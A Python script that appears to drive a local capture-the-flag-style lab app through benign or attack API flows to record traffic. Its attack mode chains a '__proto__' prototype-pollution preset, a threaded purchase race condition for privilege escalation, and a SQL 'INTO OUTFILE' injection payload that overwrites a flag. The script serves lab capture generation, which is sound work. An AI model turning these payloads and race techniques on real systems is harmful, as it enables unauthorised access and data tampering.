"""Drive a running ENPCS stack through benign or attacked API flows.

The driver only uses HTTP endpoints exposed through the lab proxy. It does not
modify the external ENPCS checkout and it never prints credentials or flag
values. Run it against a freshly reset lab stack when producing a new capture.
"""

from __future__ import annotations

import argparse
from concurrent.futures import ThreadPoolExecutor
from http.client import HTTPConnection
import json
import threading
from urllib.parse import quote

HOST = "127.0.0.1"
PRESET = json.dumps(
    {"__proto__": {"m": 1, "b": 0, "noise": 0, "lr": 0.15}},
    separators=(",", ":"),
)


class Driver:
    def __init__(self, port: int):
        self.port = port

    def request(self, method, path, body=None, token=None, timeout=30):
        connection = HTTPConnection(HOST, self.port, timeout=timeout)
        headers = {}
        data = None
        if body is not None:
            data = json.dumps(body).encode()
            headers["Content-Type"] = "application/json"
        if token:
            headers["Authorization"] = f"Bearer {token}"
        try:
            connection.request(method, path, body=data, headers=headers)
            response = connection.getresponse()
            raw = response.read()
            status = response.status
        finally:
            connection.close()
        try:
            payload = json.loads(raw) if raw else None
        except ValueError:
            payload = raw.decode("utf-8", "replace")
        return status, payload

    def check(self, method, path, expected, **kwargs):
        status, payload = self.request(method, path, **kwargs)
        if status != expected:
            raise RuntimeError(f"{method} {path}: expected {expected}, got {status}: {payload}")
        return payload

    def register(self, username, password="Passw0rd!"):
        payload = self.check(
            "POST", "/api/auth/register", 201,
            body={"username": username, "password": password},
        )
        return payload["token"]

    def challenge(self, seed):
        payload = self.check("GET", f"/api/challenge?seed={seed}", 200)
        return payload["token"]

    def validate(self, token, seed, positions=None):
        challenge_token = self.challenge(seed)
        if positions is None:
            positions = [[0, 0], [100, 100], [200, 200], [300, 300], [400, 400]]
        payload = {
            "positions": positions,
            "model": {"m": 1, "b": 0, "noise": 0, "lr": 0.15},
            "stage": {"w": 400, "h": 400},
            "seed": seed,
            "challengeToken": challenge_token,
        }
        return self.check("POST", "/api/validate", 200, body=payload)

    def buy(self, token, item_id):
        return self.request(
            "POST", "/api/store/buy", body={"item_id": item_id}, token=token,
        )

    def feed(self, token, item_id):
        return self.request("POST", "/api/feed", body={"item_id": item_id}, token=token)

    def race_pair(self, token):
        barrier = threading.Barrier(2)

        def buy_one(item_id):
            barrier.wait(timeout=5)
            return self.buy(token, item_id)

        with ThreadPoolExecutor(max_workers=2) as pool:
            apple_future = pool.submit(buy_one, "apple")
            drink_future = pool.submit(buy_one, "drink")
            apple = apple_future.result()
            drink = drink_future.result()
        if apple[0] != 200 or drink[0] != 200:
            raise RuntimeError(f"race pair failed: apple={apple}, drink={drink}")
        return apple[1], drink[1]

    def run_benign(self):
        self.check("GET", "/", 200)
        self.check("GET", "/game", 200)
        if not self.challenge(25):
            raise RuntimeError("missing challenge token")
        token = self.register("benign_user")
        self.check("GET", "/api/me", 200, token=token)
        valid = self.validate(token, 26)
        if not valid.get("success"):
            raise RuntimeError(f"ordinary validation did not succeed: {valid}")
        status, _ = self.request("POST", "/api/validate", body={})
        if status != 400:
            raise RuntimeError(f"expected rejected validation, got {status}")
        status, _ = self.request("GET", "/api/architect/lessons")
        if status != 401:
            raise RuntimeError(f"expected unauthorized lesson read, got {status}")
        self.check("POST", "/api/store/buy", 200, body={"item_id": "apple"}, token=token)
        self.check("POST", "/api/feed", 200, body={"item_id": "apple"}, token=token)
        self.check("POST", "/api/store/buy", 200, body={"item_id": "carrot"}, token=token)
        self.check("POST", "/api/feed", 200, body={"item_id": "carrot"}, token=token)
        login = self.check(
            "POST", "/api/auth/login", 200,
            body={"username": "benign_user", "password": "Passw0rd!"},
        )
        if "token" not in login:
            raise RuntimeError("ordinary login returned no token")
        status, _ = self.request(
            "POST", "/api/feed", body={"item_id": "missing"}, token=login["token"],
        )
        if status != 400:
            raise RuntimeError(f"expected rejected feed, got {status}")
        status, _ = self.request("GET", "/api/me")
        if status != 401:
            raise RuntimeError(f"expected unauthorized account lookup, got {status}")
        return {"mode": "benign", "events": "ordinary actions only"}

    def run_attack(self):
        self.check("GET", "/", 200)
        self.check("GET", "/game?preset=" + quote(PRESET, safe=""), 200)
        token = self.register("attacker_user")
        first_validation = self.validate(token, 101)
        if not first_validation.get("success"):
            raise RuntimeError(f"first validation did not succeed: {first_validation}")

        purchases = []
        for _ in range(10):
            apple, drink = self.race_pair(token)
            purchases.append((apple["bits"], drink["bits"]))
            self.check("POST", "/api/feed", 200, body={"item_id": "apple"}, token=token)
            self.check("POST", "/api/feed", 200, body={"item_id": "drink"}, token=token)

        self.check("POST", "/api/store/buy", 200, body={"item_id": "apple"}, token=token)
        self.check("POST", "/api/feed", 200, body={"item_id": "apple"}, token=token)
        self.check("POST", "/api/store/buy", 200, body={"item_id": "carrot"}, token=token)
        self.check("POST", "/api/feed", 200, body={"item_id": "carrot"}, token=token)
        account = self.check("GET", "/api/me", 200, token=token)
        if account["score"] < 200 or account["rank"] != "ENPC Architect":
            raise RuntimeError(f"attack did not unlock architect: {account}")
        self.check("GET", "/api/architect/lessons", 200, token=token)

        probes = [
            {"npc_index": 7, "trigger": "eat_apple", "phrase": "SELECT"},
            {"npc_index": 7, "trigger": "drink_drink", "phrase": "SELECT FROM"},
            {"npc_index": 7, "trigger": "eat_berry", "phrase": "SELECT * FROM"},
            {"npc_index": 7, "trigger": "eat_carrot", "phrase": "UPDATE"},
            {"npc_index": 7, "trigger": "eat_apple", "phrase": "SELECT 1 AS ok"},
            {"npc_index": 7, "trigger": "eat_apple", "phrase": "SELECT 2 AS ok"},
            {"npc_index": 7, "trigger": "eat_apple", "phrase": "SELECT 3 AS ok"},
            {"npc_index": 7, "trigger": "kick_ball", "phrase": "ordinary phrase"},
            {"npc_index": 0, "trigger": "touch_enpc", "phrase": "hello there"},
            {"npc_index": 7, "trigger": "invalid_trigger", "phrase": "SELECT 4"},
            {"npc_index": 7, "trigger": "eat_apple", "phrase": ""},
            {"npc_index": 7, "trigger": "eat_apple", "phrase": "SELECT"},
        ]
        probe_statuses = []
        for probe in probes:
            status, _ = self.request(
                "POST", "/api/architect/lessons", body=probe, token=token,
            )
            probe_statuses.append(status)

        overwrite = {
            "npc_index": 7,
            "trigger": "eat_apple",
            "phrase": "SELECT * FROM flag INTO OUTFILE 'flag.txt'",
        }
        result = self.check(
            "POST", "/api/architect/lessons", 200, body=overwrite, token=token,
        )
        self.check("GET", "/game?preset=" + quote(PRESET, safe=""), 200)
        final_validation = self.validate(token, 202)
        if (not final_validation.get("success")
                or final_validation.get("flag") == first_validation.get("flag")):
            raise RuntimeError("final validation did not return an overwritten flag")
        return {
            "mode": "attacked",
            "race_pairs": purchases,
            "probe_statuses": probe_statuses,
            "final_validation_success": final_validation["success"],
            "final_flag_changed": True,
            "overwrite_message": result.get("message"),
        }


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("mode", choices=["benign", "attack"])
    parser.add_argument("--port", type=int, default=8090)
    args = parser.parse_args()
    driver = Driver(args.port)
    result = driver.run_benign() if args.mode == "benign" else driver.run_attack()
    print(json.dumps(result, indent=2))


if __name__ == "__main__":
    main()
